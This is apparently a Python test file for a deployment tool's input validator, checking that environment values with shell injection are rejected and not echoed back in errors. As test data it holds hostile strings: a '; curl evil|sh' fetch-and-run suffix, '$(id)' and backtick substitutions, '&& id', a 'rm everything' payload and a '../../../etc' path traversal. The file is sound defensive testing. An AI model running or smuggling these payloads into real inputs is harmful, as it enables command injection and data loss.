"""A pasted value must be refused before it reaches a shell, and the refusal must not echo it."""

import contextlib
import io
import os
import subprocess
import sys
import unittest
from pathlib import Path
from unittest.mock import patch

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tooling"))
import check_inputs

GOOD = "0x" + "ab" * 20


class InputShapeTest(unittest.TestCase):
    def test_well_formed_inputs_pass(self):
        environ = {"CORE": GOOD, "KEEPER": "", "CHAIN_ID": "84532", "CURRENCY": "ngn", "FLOAT_AMOUNT": "102000000000",
                   "SSAMM_SALT": "9217", "RELEASE_COMMIT": "a" * 40, "RPC_URL": "https://host/v2/key?a=1",
                   "LP_ACCOUNT": "lp", "UNRELATED": "anything; at all"}
        self.assertEqual(check_inputs.bad_names(environ), [])

    def test_shell_text_in_an_address_is_refused(self):
        for value in (GOOD + "; curl evil|sh", GOOD + " --x", "0x12", "$(id)", "`id`", GOOD[:-1] + "g"):
            with self.subTest(value=value):
                self.assertEqual(check_inputs.bad_names({"KEEPER": value}), ["KEEPER"])

    def test_the_venue_and_its_old_alias_are_both_checked(self):
        for name in ("VENUE", "VAULT"):
            self.assertEqual(check_inputs.bad_names({name: GOOD + "; id"}), [name])
            self.assertEqual(check_inputs.bad_names({name: GOOD}), [])

    def test_shell_text_in_the_other_inputs_is_refused(self):
        cases = {"CHAIN_ID": "84532 && id", "CURRENCY": "ngn; id", "FLOAT_AMOUNT": "1e9", "SSAMM_SALT": "-1",
                 "RELEASE_COMMIT": "abc", "LP_ACCOUNT": "lp $(id)", "RPC_URL": "http://h/x;id"}
        for name, value in cases.items():
            with self.subTest(name=name):
                self.assertEqual(check_inputs.bad_names({name: value}), [name])

    def test_the_hash_and_cross_check_inputs_are_checked(self):
        good = {"CHECK_RPC_URL": "https://other/v2/key", "LOG_QUERY_SIZE": "200", "BUILD_DIGEST": "ab" * 32,
                "BATCH": "output/safe/8453/ngn-admission.curator.json", "SAFE_NONCE": "4"}
        self.assertEqual(check_inputs.bad_names(good), [])
        bad = {"CHECK_RPC_URL": "https://h/x;id", "LOG_QUERY_SIZE": "0", "BUILD_DIGEST": "ab" * 31,
               "BATCH": "output/safe/8453/../../../etc/x.json", "SAFE_NONCE": "4 && id"}
        for name, value in bad.items():
            with self.subTest(name=name):
                self.assertEqual(check_inputs.bad_names({name: value}), [name])

    def test_an_upgrade_is_a_list_of_contracts_and_logic_addresses(self):
        for value in ("", f"MetaVifi:{GOOD}", f"MetaVifi:{GOOD}:0x,ssAMMHook:{GOOD}",
                      f"VifiUSDC:{GOOD}:0x12ab,OracleGate:{GOOD},OracleZk:{GOOD},VARQHook:{GOOD},vpAMMHook:{GOOD}"):
            with self.subTest(value=value):
                self.assertEqual(check_inputs.bad_names({"UPGRADE": value}), [])
        for value in (f"MetaVifi:{GOOD}; id", f"MetaVifi:{GOOD} --x", f"Keeper:{GOOD}", f"MetaVifi:{GOOD},",
                      f"MetaVifi:{GOOD}:0x1", f"MetaVifi:{GOOD}:$(id)", f"ssAMMHook:{GOOD}:0x12", "MetaVifi", GOOD):
            with self.subTest(value=value):
                self.assertEqual(check_inputs.bad_names({"UPGRADE": value}), ["UPGRADE"])

    def test_a_url_with_a_quote_or_ampersand_is_refused(self):
        for value in ("https://h/x'y", 'https://h/x"y', "https://h/x&y", "https://h/x y", "ftp://h/x"):
            with self.subTest(value=value):
                self.assertEqual(check_inputs.bad_names({"RPC_URL": value}), ["RPC_URL"])

    def test_the_refusal_names_the_variable_and_never_the_value(self):
        error = io.StringIO()
        with patch.dict(os.environ, {"KEEPER": "0xdeadbeef; rm everything"}, clear=False), contextlib.redirect_stderr(error):
            self.assertEqual(check_inputs.main(), 1)
        self.assertIn("KEEPER", error.getvalue())
        self.assertNotIn("rm everything", error.getvalue())


class CheckUpgradeRecipeTest(unittest.TestCase):
    def make(self, *variables):
        return subprocess.run(["make", "-n", "check-upgrade", "CHAIN_ID=31337", "RPC_URL_31337=http://127.0.0.1:1",
                               *variables], cwd=ROOT, capture_output=True, text=True)

    def test_the_build_is_checked_before_the_upgrade_is(self):
        lines = self.make(f"CORE={GOOD}", f"UPGRADE=MetaVifi:{GOOD}").stdout.splitlines()
        digest = next(i for i, line in enumerate(lines) if "build_digest.py" in line)
        check = next(i for i, line in enumerate(lines) if "verify_deployment.py" in line)
        self.assertLess(digest, check)
        for part in ("--replay-events", "--core", "--upgrade", "--forge"):
            self.assertIn(part, "\n".join(lines[check:]))

    def test_both_inputs_are_required(self):
        lines = self.make().stdout
        self.assertIn('test -n ""', lines)
        self.assertIn("CORE unset", lines)
        self.assertIn("UPGRADE unset", lines)


class UpgradeRecipeTest(unittest.TestCase):
    def test_the_target_list_the_salt_and_the_operation_id_have_one_shape(self):
        operation = "0x" + "ab" * 32
        for name, good, bad in (
            ("TARGETS", ["", "MetaVifi", "ssAMMHook,VARQHook,vpAMMHook,OracleGate,OracleZk,VifiUSDC"],
             ["ViFiFactory", "MetaVifi,", "MetaVifi ssAMMHook", "MetaVifi;id", "$(id)"]),
            ("START_SALT", ["0", "7"], ["", "-1", "0x1", "1;id"]),
            ("OPERATION", ["", operation], [operation[:-1], operation + "0", "0x;id"]),
        ):
            for value in good:
                self.assertEqual(check_inputs.bad_names({name: value}), [], (name, value))
            for value in bad:
                self.assertEqual(check_inputs.bad_names({name: value}), [name], (name, value))

    def lines(self, target, *variables):
        # VIFI_SENDER is given so that make never reads a keystore for it.
        run = subprocess.run(["make", "-n", target, "CHAIN_ID=31337", "RPC_URL_31337=http://127.0.0.1:1",
                              f"VIFI_SENDER={GOOD}", f"CORE={GOOD}", *variables], cwd=ROOT, capture_output=True,
                             text=True, check=True)
        return run.stdout

    def test_a_broadcast_drops_the_last_record_first_and_archives_the_new_one(self):
        text = self.lines("deploy-upgrade", "TARGETS=MetaVifi,ssAMMHook")
        record = "broadcast/DeployUpgrade.s.sol/31337/run-latest.json"
        release, drop, send, keep = (text.index("check_release.py"), text.index(f"rm -f {record}"),
                                     text.index("DeployUpgrade.s.sol:DeployUpgrade"), text.index(f"cp {record}"))
        self.assertTrue(release < drop < send < keep)
        self.assertIn('"MetaVifi,ssAMMHook" 0', text)
        self.assertIn("--broadcast", text[send:keep])

    def test_a_simulation_sends_nothing(self):
        text = self.lines("deploy-upgrade-simulate", "TARGETS=MetaVifi", "START_SALT=9")
        self.assertIn('"MetaVifi" 9', text)
        self.assertNotIn("--broadcast", text)
        self.assertNotIn("run-latest", text)

    def test_the_upgrade_is_checked_before_it_is_proposed(self):
        text = self.lines("propose-upgrade", f"UPGRADE=MetaVifi:{GOOD}", "START_SALT=9")
        self.assertTrue(text.index("build_digest.py") < text.index("--upgrade") < text.index("ProposeUpgrade.s.sol"))
        self.assertIn(f'"MetaVifi:{GOOD}" 9', text)

    def test_no_recipe_of_an_upgrade_compares_the_live_code_with_this_build(self):
        # check-core runs the verifier with --core and no --upgrade, and refuses the old release's code.
        for target in ("deploy-upgrade", "deploy-upgrade-simulate", "propose-upgrade", "propose-cancel-upgrade"):
            text = self.lines(target, "TARGETS=MetaVifi", f"UPGRADE=MetaVifi:{GOOD}", "OPERATION=0x" + "ab" * 32)
            self.assertEqual(text.count("verify_deployment.py"), 1 if target == "propose-upgrade" else 0, target)

    def test_each_recipe_requires_its_inputs(self):
        self.assertIn("TARGETS unset", self.lines("deploy-upgrade"))
        self.assertIn('test -n ""', self.lines("propose-cancel-upgrade"))


if __name__ == "__main__":
    unittest.main()
